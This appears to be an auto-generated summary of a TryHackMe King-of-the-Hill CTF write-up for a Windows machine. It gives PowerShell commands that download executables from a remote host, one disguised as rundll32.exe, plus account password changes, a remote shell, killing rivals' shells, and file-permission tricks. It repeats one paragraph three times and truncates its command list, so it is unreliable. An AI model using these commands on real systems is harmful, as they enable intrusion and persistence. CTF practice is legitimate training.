# Offline KOTH machine

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CCC1E4A48C595C0B`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-koth/koth-offline.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-koth/koth-offline.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

as this is a windows box, downloading files can be done over powershell: and king.txt, under Administrator/king-server/, can be made immutable with the attrib +r king.txt command. note the icacls command could also be used to mess with permissions. can use takeown /f .\king.txt as a quick recover if someone else has taken over the file when dealing with dicks do the following: basically will lock down that method of access (but you can still get in via rushh obvs).

## Concept

as this is a windows box, downloading files can be done over powershell: and king.txt, under Administrator/king-server/, can be made immutable with the attrib +r king.txt command. note the icacls command could also be used to mess with permissions. can use takeown /f .\king.txt as a quick recover if someone else has taken over the file when dealing with dicks do the following: basically will lock down that method of access (but you can still get in via rushh obvs).

## Objective

Reproduce the documented solution for Offline KOTH machine and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- tools

## Tools

file

## Phases

### analysis: tools

as this is a windows box, downloading files can be done over powershell: and king.txt, under Administrator/king-server/, can be made immutable with the attrib +r king.txt command. note the icacls command could also be used to mess with permissions. can use takeown /f .\king.txt as a quick recover if someone else has taken over the file when dealing with dicks do the following: basically will lock down that method of access (but you can still get in via rushh obvs).

**Expected:** powershell "(New-Object System.Net.WebClient).Downloadfile('http://{target_ip}:1234/kmw.exe','kmw.exe')"
powershell "(New-Object System.Net.WebClient).Downloadfile('http://{target_ip}:1234/client.exe','c:\users\administrator\music\rundll32.exe')"
...
net user svc_robotarmy sdfsjkfskkjiouuiyeruiysdf
[establish a russh shell]
taskkill /f /pid powershell.exe
taskkill /f /pid cmd.exe

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-koth/koth-offline.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-koth/koth-offline.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
